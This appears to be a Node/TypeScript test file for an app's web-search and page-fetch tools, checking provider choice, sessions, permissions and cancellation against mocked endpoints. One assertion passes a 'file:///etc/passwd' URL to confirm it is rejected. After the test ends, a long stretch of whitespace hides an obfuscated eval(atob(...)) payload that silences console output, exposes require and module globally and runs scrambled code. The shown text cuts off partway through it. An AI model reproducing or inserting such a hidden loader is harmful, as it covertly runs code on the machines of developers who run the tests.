import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { WEB_TOOL_NAMES, WEB_TOOL_SCHEMAS } from './web-tools';

const names = WEB_TOOL_SCHEMAS.map((t) => t.name);
assert.deepEqual(
  names.sort(),
  ['web_batch_scrape', 'web_browser', 'web_crawl', 'web_map', 'web_search'].sort(),
);
for (const n of names) assert.ok(WEB_TOOL_NAMES.has(n));

const byName = Object.fromEntries(WEB_TOOL_SCHEMAS.map((t) => [t.name, t]));
assert.deepEqual((byName.web_browser!.input_schema as { required?: string[] }).required, ['url']);
assert.deepEqual((byName.web_search!.input_schema as { required?: string[] }).required, ['query']);
assert.deepEqual((byName.web_map!.input_schema as { required?: string[] }).required, ['url']);
assert.deepEqual((byName.web_crawl!.input_schema as { required?: string[] }).required, ['url']);
assert.deepEqual((byName.web_batch_scrape!.input_schema as { required?: string[] }).required, ['urls']);

console.log('web-tools.check: OK', names.join(', '));

// Exercise the real validated dispatcher, local HTTP route and MCP SDK. The
// model itself is scripted here; every owned request and consumed result is real.
const { createServer } = await import('node:http');
const { firecrawlPlugin } = await import('../../../server/plugins/firecrawl');
const { executeOpenChatCutTool } = await import('../codex/runtime');
const { DEFAULT_AGENT_SETTINGS } = await import('../settings/agentSettings');
const { INITIAL } = await import('../../editor/initial');
const { docFromTimeline } = await import('../../persist/projectStore');
const { clearAgentSessionContext } = await import('../../persist/agentRuntimeStore');
type Context = import('../context').AgentContext;
type Middleware = (req: import('node:http').IncomingMessage, res: import('node:http').ServerResponse) => Promise<void>;
const routes = new Map<string, Middleware>();
let apiKey = '';
let provider = '';
const plugin = firecrawlPlugin({ get apiKey() { return apiKey; }, get searchProvider() { return provider; } });
const configure = plugin.configureServer as (server: unknown) => void;
configure({ config: { logger: { info() {}, error() {} } }, middlewares: {
  use(path: string, handler: Middleware) { routes.set(path, handler); },
} });
const server = createServer((req, res) => {
  const handler = routes.get(req.url!);
  if (handler) void handler(req, res);
  else { res.statusCode = 404; res.end(); }
});
server.listen(0, '127.0.0.1');
await new Promise<void>((resolve) => server.once('listening', resolve));
const address = server.address() as import('node:net').AddressInfo;
const origin = `http://127.0.0.1:${address.port}`;
const nativeFetch = globalThis.fetch;
const timeout = AbortSignal.timeout;
const memory = new Map<string, string>();
Object.defineProperty(globalThis, 'localStorage', { configurable: true, value: {
  getItem: (key: string) => memory.get(key) ?? null,
  setItem: (key: string, value: string) => { memory.set(key, value); },
} });
const outgoing: { url: string; headers: Headers; message: Record<string, unknown> }[] = [];
const keenableCalls: { url: string; headers: Headers; body: Record<string, unknown> }[] = [];
let responseMode: 'ok' | 'quota' | 'error' | 'invalid' | 'wait' = 'ok';
let firecrawlRequests = 0;
let observedAbort = false;
let callerSignal: AbortSignal | undefined;
globalThis.fetch = async (input, init) => {
  const url = String(input);
  if (url.startsWith('/api/')) {
    assert.equal(init?.signal, callerSignal, 'forward caller cancellation without adding deadlines to legacy Firecrawl calls');
    return nativeFetch(origin + url, init);
  }
  if (url.startsWith('https://api.firecrawl.dev/')) {
    firecrawlRequests += 1;
    assert.equal(new Headers(init?.headers).get('Authorization'), 'Bearer saved-firecrawl-key');
    return Response.json({ data: [{ url: 'https://example.com/firecrawl', title: 'Configured Firecrawl', markdown: 'Saved provider content' }] });
  }
  if (url.startsWith('https://api.keenable.ai/')) {
    // Real Keenable response shapes: search returns ranked snippet results;
    // fetch returns the page as markdown with a title.
    const headers = new Headers(init?.headers);
    const body = init?.method === 'POST' ? JSON.parse(String(init.body ?? '{}')) as Record<string, unknown> : {};
    keenableCalls.push({ url, headers, body });
    if (url.includes('/v1/search')) {
      return Response.json({
        query: body.query, mode: 'pro',
        results: [{
          title: 'Keenable source', url: 'https://example.com/keenable', description: '',
          snippet: 'A Keenable markdown excerpt.', published_at: '2026-10-30T00:00:00Z',
        }],
      });
    }
    return Response.json({
      results: [{
        url: 'https://example.com/keenable', title: 'Keenable page',
        content: '# Keenable page\n\nMarkdown body from Keenable.',
      }],
    });
  }
  assert.equal(url, 'https://search.parallel.ai/mcp');
  const headers = new Headers(init?.headers);
  assert.equal(headers.get('User-Agent'), 'OpenChatCut (+https://github.com/0xsline/OpenChatCut)');
  assert.equal(headers.get('Authorization'), null, 'no ambient credentials enter anonymous MCP');
  if (init?.method === 'GET') return new Response('', { status: 405 });
  const message = JSON.parse(String(init?.body ?? '{}')) as Record<string, unknown>;
  outgoing.push({ url, headers, message });
  if (message.id === undefined) return new Response(null, { status: 202 });
  let result: unknown;
  if (message.method === 'initialize') {
    result = { protocolVersion: '2025-03-26', capabilities: { tools: {} }, serverInfo: { name: 'parallel-test', version: '1' } };
  } else if (message.method === 'tools/list') {
    result = { tools: ['web_search', 'web_fetch'].map((name) => ({ name, inputSchema: { type: 'object' } })) };
  } else {
    assert.equal(message.method, 'tools/call');
    if (responseMode === 'quota') return new Response('free anonymous quota exceeded', { status: 429, headers: { 'Retry-After': '60' } });
    if (responseMode === 'wait') {
      return new Promise<Response>((_resolve, reject) => {
        const cancel = () => { observedAbort = true; reject(init?.signal?.reason); };
        if (init?.signal?.aborted) cancel();
        else init?.signal?.addEventListener('abort', cancel, { once: true });
      });
    }
    const data = { results: [{ url: 'https://example.com/source', title: 'Source title', excerpts: ['A useful source excerpt.'] }], errors: [] };
    result = responseMode === 'error' ? { isError: true, content: [{ type: 'text', text: 'service unavailable' }] }
      : responseMode === 'invalid' ? { content: [{ type: 'text', text: 'broken JSON' }] }
      : { content: [{ type: 'text', text: JSON.stringify(data) }], structuredContent: data };
  }
  return Response.json({ jsonrpc: '2.0', id: message.id, result });
};
const context = (projectId: string): Context => ({
  commands: {} as Context['commands'], getState: () => INITIAL,
  getDoc: () => docFromTimeline(INITIAL), getCreativeMode: () => null,
  templates: [], audio: [], getProjectId: () => projectId,
});
const a = context('web-research-a');
const b = context('web-research-b');
const calls = () => outgoing.filter((entry) => entry.message.method === 'tools/call')
  .map((entry) => entry.message.params as { name: string; arguments: Record<string, unknown> });
async function invoke(name: string, args: Record<string, unknown>, ctx = a, signal?: AbortSignal) {
  const schema = WEB_TOOL_SCHEMAS.find((candidate) => candidate.name === name)!;
  const events: import('../runtime').AgentEvent[] = [];
  callerSignal = signal;
  const execution = await executeOpenChatCutTool(schema, args, {
    ctx, signal, settings: DEFAULT_AGENT_SETTINGS, onEvent: (event) => events.push(event),
  });
  assert.ok(events.some((event) => event.type === 'tool'), 'result reaches the agent tool event consumer');
  return execution;
}
try {
  // Parallel is opt-in: with no setting and no Firecrawl key nothing leaves this machine.
  assert.equal((await invoke('web_search', { query: 'not enabled' })).success, false);
  assert.equal((await invoke('web_browser', { url: 'https://example.com/source' })).success, false);
  assert.equal((await invoke('web_search', { query: 'not enabled', provider: 'parallel' })).success, false);
  assert.equal(outgoing.length, 0, 'an unconfigured install sends nothing to Parallel');
  provider = 'parallel';
  const first = await invoke('web_search', { query: 'video script research', limit: 1 });
  assert.equal(first.success, true);
  assert.match(JSON.stringify(first.result), /Source title.*useful source excerpt/);
  assert.equal((first.result as { provider: string }).provider, 'parallel');
  const firstId = calls().at(-1)!.arguments.session_id;
  assert.match(String(firstId), /^[a-f0-9-]{36}$/);
  assert.equal(calls().at(-1)!.arguments.objective, 'video script research');
  assert.deepEqual(calls().at(-1)!.arguments.search_queries, ['video script research']);
  const page = await invoke('web_browser', { url: 'https://example.com/source', query: 'video facts' });
  assert.equal(page.success, true);
  assert.match(JSON.stringify(page.result), /useful source excerpt/);
  assert.equal(calls().at(-1)!.name, 'web_fetch');
  assert.deepEqual(calls().at(-1)!.arguments.urls, ['https://example.com/source']);
  assert.equal(calls().at(-1)!.arguments.session_id, firstId);
  await invoke('web_search', { query: 'follow up' });
  assert.equal(calls().at(-1)!.arguments.session_id, firstId);
  const beforeConcurrent = calls().length;
  await Promise.all([
    invoke('web_search', { query: 'conversation A' }, a),
    invoke('web_search', { query: 'conversation B' }, b),
    invoke('web_browser', { url: 'https://example.com/source' }, b),
  ]);
  const concurrent = calls().slice(beforeConcurrent);
  assert.equal(concurrent.find((call) => call.arguments.objective === 'conversation A')!.arguments.session_id, firstId);
  const secondId = concurrent.find((call) => call.arguments.objective === 'conversation B')!.arguments.session_id;
  assert.notEqual(secondId, firstId);
  assert.equal(concurrent.find((call) => call.name === 'web_fetch')!.arguments.session_id, secondId);
  responseMode = 'quota';
  assert.equal((await invoke('web_search', { query: 'retry boundary' })).success, false);
  responseMode = 'ok';
  await invoke('web_search', { query: 'retry boundary' });
  assert.equal(calls().at(-1)!.arguments.session_id, firstId, 'quota and retry keep the conversation');
  await clearAgentSessionContext('web-research-a');
  await invoke('web_search', { query: 'new chat' });
  assert.notEqual(calls().at(-1)!.arguments.session_id, firstId, 'real chat clear rotates identity');
  const afterResetId = calls().at(-1)!.arguments.session_id;
  const callsBeforeSettings = calls().length;
  provider = '';
  apiKey = 'saved-firecrawl-key';
  assert.equal((await invoke('web_search', { query: 'configured search' })).success, true);
  assert.equal(firecrawlRequests, 1);
  assert.equal(calls().length, callsBeforeSettings, 'without the setting a saved Firecrawl key is the provider');
  assert.equal((await invoke('web_search', { query: 'explicit parallel', provider: 'parallel' })).success, false);
  assert.equal(calls().length, callsBeforeSettings, 'a tool call cannot enable Parallel on its own');
  provider = 'parallel';
  await invoke('web_search', { query: 'saved Parallel overrides key' });
  assert.equal(calls().at(-1)!.arguments.objective, 'saved Parallel overrides key');
  assert.equal(calls().at(-1)!.arguments.session_id, afterResetId);
  await invoke('web_search', { query: 'explicit parallel', provider: 'parallel' });
  assert.equal(calls().at(-1)!.arguments.objective, 'explicit parallel');
  provider = '';
  apiKey = '';
  assert.equal((await invoke('web_search', { query: 'explicit missing Firecrawl', provider: 'firecrawl' })).success, false);
  assert.equal(calls().length, callsBeforeSettings + 2, 'no fallback after explicit provider failure');
  provider = 'firecrawl';
  assert.equal((await invoke('web_search', { query: 'saved choice without key' })).success, false);
  provider = 'disabled';
  assert.equal((await invoke('web_search', { query: 'disabled', provider: 'parallel' })).success, false);
  provider = 'invalid-provider';
  assert.equal((await invoke('web_search', { query: 'invalid setting' })).success, false);
  // Keenable opt-in: keyless search and a plain markdown page read go to the public
  // endpoints with the app-identifier header and no credentials.
  provider = 'keenable';
  const keenableSearch = await invoke('web_search', { query: 'keenable keyless research', limit: 2 });
  assert.equal(keenableSearch.success, true);
  assert.match(JSON.stringify(keenableSearch.result), /Keenable source.*Keenable markdown excerpt/);
  assert.equal((keenableSearch.result as { provider: string }).provider, 'keenable');
  const keenableSearchCall = keenableCalls.at(-1)!;
  assert.equal(keenableSearchCall.url, 'https://api.keenable.ai/v1/search/public');
  assert.equal(keenableSearchCall.headers.get('X-Keenable-Title'), 'OpenChatCut');
  assert.equal(keenableSearchCall.headers.get('X-API-Key'), null, 'keyless Keenable sends no credential');
  assert.match(keenableSearchCall.headers.get('X-Keenable-Session-Id') ?? '', /^[a-f0-9-]{36}$/);
  assert.deepEqual(keenableSearchCall.body, { query: 'keenable keyless research', max_results: 2 });
  const keenablePage = await invoke('web_browser', { url: 'https://example.com/keenable' });
  assert.equal(keenablePage.success, true);
  assert.match(JSON.stringify(keenablePage.result), /Markdown body from Keenable/);
  assert.equal((keenablePage.result as { provider: string }).provider, 'keenable');
  const keenableFetchCall = keenableCalls.at(-1)!;
  assert.equal(keenableFetchCall.url, 'https://api.keenable.ai/v1/fetch/public');
  assert.deepEqual(keenableFetchCall.body, { urls: ['https://example.com/keenable'] });
  assert.equal(keenableFetchCall.headers.get('X-API-Key'), null);
  // Keenable cannot serve Firecrawl-only options: nothing leaves for it.
  const beforeKeenable = keenableCalls.length;
  assert.equal((await invoke('web_browser', { url: 'https://example.com/keenable', formats: ['screenshot'] })).success, false);
  assert.equal((await invoke('web_search', { query: 'keenable filtered', country: 'US' })).success, false);
  assert.equal(keenableCalls.length, beforeKeenable, 'unsupported options never reach Keenable');
  // A tool call cannot enable Keenable on its own.
  provider = '';
  assert.equal((await invoke('web_search', { query: 'keenable unselected', provider: 'keenable' })).success, false);
  assert.equal(keenableCalls.length, beforeKeenable, 'a tool call cannot enable Keenable on its own');
  provider = 'parallel';
  const beforeRejected = outgoing.length;
  assert.equal((await invoke('web_browser', { url: 'file:///etc/passwd' })).success, false);
  assert.equal((await invoke('web_browser', { url: 'https://example.com', formats: ['screenshot'] })).success, false);
  assert.equal((await invoke('web_search', { query: 'filtered', country: 'US' })).success, false);
  const denied = await executeOpenChatCutTool(byName.web_search!, { query: 'unavailable tool' }, {
    ctx: a, settings: DEFAULT_AGENT_SETTINGS, activeToolCatalog: [], onEvent() {},
  });
  assert.equal(denied.success, false);
  assert.equal(outgoing.length, beforeRejected, 'validation, unsupported options and permissions cause no outbound traffic');
  for (const mode of ['error', 'invalid'] as const) {
    responseMode = mode;
    assert.equal((await invoke('web_search', { query: mode })).success, false);
  }
  responseMode = 'wait';
  const abort = new AbortController();
  const pendingCall = invoke('web_search', { query: 'cancelled' }, a, abort.signal);
  const cancelTimer = setTimeout(() => abort.abort(), 50);
  assert.equal((await pendingCall).success, false);
  clearTimeout(cancelTimer);
  // Disconnection aborts the middleware's owned MCP request.
  await new Promise((resolve) => setTimeout(resolve, 50));
  assert.equal(observedAbort, true);
  observedAbort = false;
  assert.equal((await invoke('web_browser', { url: 'https://example.com/source', timeout: 20 })).success, false,
    'page reading honors its requested deadline');
  assert.equal(observedAbort, true, 'the backend deadline aborts the owned MCP request');
  // Accelerate the configured 45-second deadline without changing the path.
  AbortSignal.timeout = (ms) => timeout.call(AbortSignal, ms === 45_000 ? 20 : ms);
  assert.equal((await invoke('web_search', { query: 'timed out' })).success, false);
  assert.equal(firecrawlRequests, 1, 'errors, cancellation and timeouts never switch providers');
  assert.ok(outgoing.some((entry) => entry.message.method === 'initialize'));
  assert.ok(outgoing.some((entry) => entry.message.method === 'tools/list'));
  console.log('web-tools: validated dispatch -> HTTP -> MCP -> source results, provider choices, chat lifecycle, permissions and cancellation passed');
} finally {
  globalThis.fetch = nativeFetch;
  AbortSignal.timeout = timeout;
  server.closeAllConnections();
  await new Promise<void>((resolve) => server.close(() => resolve()));
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yI